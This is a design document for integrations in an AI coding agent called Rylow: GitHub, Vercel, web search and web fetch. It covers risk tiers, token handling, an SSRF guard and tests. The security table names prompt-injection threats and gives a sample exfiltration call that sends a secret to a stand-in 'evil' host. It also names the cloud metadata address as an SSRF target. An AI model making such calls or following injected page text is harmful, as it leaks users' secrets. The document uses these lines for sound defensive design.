# GitHub, Vercel and Web (Search/Fetch) Integrations

**Purpose and scope.** This document decides when Rylow uses a **native adapter** versus an **MCP server** for GitHub and Vercel, and specifies the provider-agnostic `web_search` and `web_fetch` tools.

**Guiding rule (owner requirement):** don't build individual integrations unnecessarily. Prefer MCP for breadth, and keep a small native surface only where the core loop needs reliability (PR creation and CI-check status for verification).

> **Verification status.** The research passes (2026-11-15) produced **no verified findings** about GitHub's or Vercel's official MCP servers, their endpoints and scopes, or web-search API free tiers. Everything in this document about those services is marked **UNVERIFIED** and must be checked against official docs at the start of M5. Only the architecture is decided here.

---

## 1. GitHub

### 1.1 Options

| Option | Pros | Cons |
|---|---|---|
| **A. `gh` CLI** (if installed and authenticated) | User's existing auth; no token handling by Rylow; broad coverage; JSON output (`--json`) | Optional dependency; output formats change; spawns processes |
| **B. REST/GraphQL via `fetch`** with a fine-grained PAT (`GITHUB_TOKEN` or keychain) | No extra binary | Rylow must handle tokens, pagination and rate limits |
| **C. Official GitHub MCP server** (remote Streamable HTTP or local) | Breadth (issues, PRs, reviews, actions, code search) without Rylow code | UNVERIFIED endpoint/auth details; many tools (lazy exposure needed); remote server sees repo data |

### 1.2 Decision

- **Native minimal adapter (`@rylow/integrations/github`)** for the operations the agent loop relies on:
  - `gh_pr_create` (R3: outward-facing; always asks; shows title, body, base, head)
  - `gh_pr_view` (R0 network-read → treated as R2 network by default, auto-allowed when `web.allowGitHubRead` is true)
  - `gh_checks` (status of CI checks for a ref/PR; used in verification)
  - `gh_issue_view` (R2)
  - Backend order: `gh` CLI if on PATH and `gh auth status` succeeds → else REST with a token from `GITHUB_TOKEN`/keychain → else tools not registered.
  - Issue/PR bodies and comments are **untrusted content** (wrapped; never instructions).
- **Everything else** (labels, reviews, actions logs, releases, code search across orgs) goes through the **official GitHub MCP server** when the user adds it (`rylow mcp add github …`). `rylow doctor` and `/mcp` offer a one-step preset. The preset's URL/command is UNVERIFIED and is filled in M5 from GitHub's docs.
- **Git operations stay native and local** (`git_*` tools). Pushing (`git push`) is **R3** and never automatic, including `git.autoCommit` (which only commits locally).

### 1.3 Token guidance

- Recommend **fine-grained PATs** scoped to selected repositories, with minimal permissions:
  - read: contents, metadata, pull requests, issues, checks
  - write: pull requests, only if PR creation is wanted
- Exact permission names are UNVERIFIED; take them from GitHub docs in M5.
- Tokens are never placed in the model context. Authorization headers are redacted in logs.
- In `gh` mode, Rylow never reads `gh`'s stored token; it just invokes `gh`.

## 2. Vercel

- **Decision:** **no native adapter** in M5. Support Vercel through:
  1. the official **Vercel MCP server**, if available (UNVERIFIED: existence, URL, OAuth scopes), added via `rylow mcp add vercel …` with a preset; or
  2. the `vercel` CLI via the normal `shell` tool, with command classification:
     - `vercel deploy --prod`, `vercel env rm`, `vercel domains rm` → **R3**
     - `vercel ls`, `vercel inspect`, `vercel logs` → R2
- Deploy operations are **outward-facing (R3)** and always require approval, regardless of mode except `yolo`.
- Environment variable *values* are secrets. Rylow redacts output of `vercel env pull` and never reads `.env*` files without R3 approval.
- Token: `VERCEL_TOKEN` (env/keychain). Scope guidance comes from Vercel docs in M5 (UNVERIFIED).

## 3. `web_search` (provider-agnostic)

```ts
// tool input
{ query: string; maxResults?: number /* default 5, max 10 */; recencyDays?: number; site?: string }
// tool output (wrapped as <untrusted source="web_search:<provider>">)
{ provider: string; results: Array<{ title: string; url: string; snippet: string; published?: string }> }
```

Adapters, chosen by `web.searchProvider` (`"auto"` picks the first configured):

| Adapter | Auth | Notes | Free tier |
|---|---|---|---|
| `brave` | `BRAVE_API_KEY` | REST | **UNVERIFIED** |
| `tavily` | `TAVILY_API_KEY` | LLM-oriented results | **UNVERIFIED** |
| `exa` | `EXA_API_KEY` | Neural search | **UNVERIFIED** |
| `searxng` | none (self-hosted URL in `web.searxngUrl`) | Free if the user runs it (e.g. Docker); JSON format must be enabled on the instance | Free (self-hosted) |
| `provider-native` | the active model provider | Some providers offer server-side search tools; e.g. Gemini grounding is **not available on the free tier for Gemini 3.x Flash/Flash-Lite**, while paid Gemini 3+ includes 5,000 grounded searches per month (shared) then $14 per 1,000 (extracted from https://aistudio.google.com/docs/pricing, checked 2026-11-15; fast-changing) | varies |
| `mcp` | any MCP server exposing search | via `mcp__*` | — |

- If nothing is configured, `web_search` is **not registered**, and `/doctor` explains the options. Rylow never scrapes search-engine HTML pages, which would violate their terms.
- Risk: **R2** (network). `web.enabled` (default `true`) and `web.allowedDomains` / `web.deniedDomains` apply to `web_fetch`. Under the OS sandbox, network for *tools* is separate from Rylow's own provider/search HTTP calls, which originate in the Rylow process.

## 4. `web_fetch`

```ts
{ url: string; format?: "markdown" | "text" | "raw"; maxBytes?: number /* default 200_000, cap web.maxFetchBytes */ }
→ { url: string; finalUrl: string; status: number; contentType: string; content: string; truncated: boolean }
```

- Only `http`/`https`. Private, loopback and link-local addresses (`127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`, `169.254/16`, `::1`, `fc00::/7`, `fe80::/10`) are **blocked** by default (SSRF guard), re-checked after DNS resolution and on every redirect (max 5). Override with `web.allowPrivateNetwork` (user layer only).
- HTML is converted to Markdown with a small in-house converter (strip scripts, styles and hidden elements; keep headings, links, code, tables). If needed, `turndown` (MIT) is a candidate dependency (UNVERIFIED version), decided in M5.
- Output is wrapped as `<untrusted source="web_fetch:<host>">`. Pages commonly carry prompt injections, and the policy engine gates any follow-up action.
- Sends an honest `User-Agent: Rylow/<version> (+https://github.com/<org>/rylow)` (no impersonation). Respect `robots.txt`? Rylow fetches single URLs on user or agent request, not crawls. Robots handling is an open question; default to not crawling.
- Cache: 15 min in-memory per session by URL.

## 5. Settings introduced

`web.enabled` (true), `web.searchProvider` ("auto"), `web.searxngUrl` (null), `web.maxFetchBytes` (200000), `web.allowedDomains` ([]), `web.deniedDomains` ([]), `web.allowPrivateNetwork` (false), `web.allowGitHubRead` (true), `web.fetchTimeoutMs` (20000).

## 6. Failure modes and security

| Threat | Mitigation |
|---|---|
| Prompt injection in web pages, issues and PR comments | Untrusted wrappers; R3 actions always ask; injection canary tests |
| SSRF to cloud metadata (`169.254.169.254`) or a local admin UI | Private-range block after DNS + per redirect |
| Data exfiltration via URL query (`web_fetch("https://evil/?d=<secret>")`) | Secrets never in context; `web.allowedDomains` optional strict mode; R2 asks by default in `ask`/`auto-edit` |
| Accidental PR/deploy | R3 + explicit approval showing target repo/branch/project |
| Token leakage in logs | Header redaction; tokens never in events |

## 7. Dependencies and licensing

No new mandatory deps. `gh` and `vercel` CLIs are optional and user-installed. A Markdown converter is in-house, or `turndown` (MIT, UNVERIFIED version).

## 8. Acceptance criteria and tests

- With the `gh` CLI absent and no token: GitHub tools are not registered and nothing crashes.
- A mock `gh` binary fixture (a script on PATH in tests) returns JSON. `gh_checks` is parsed into structured `{name, status, conclusion}`.
- REST fallback against a local mock server: pagination, 403 rate limit with reset header → backoff.
- `web_fetch` SSRF tests: direct private IP, DNS that resolves to private, redirect to private. All blocked.
- `web_search` adapter contract tests against recorded fixtures (no live calls in CI).

## 9. Open questions (all to resolve at M5 start from official docs)

1. GitHub MCP server: official URL, auth (OAuth vs PAT), toolsets, read-only mode flag.
2. Vercel MCP server: existence, URL, OAuth/CIMD support, scopes.
3. Brave/Tavily/Exa current free-tier quotas and terms.
4. robots.txt policy for agent-initiated single fetches.
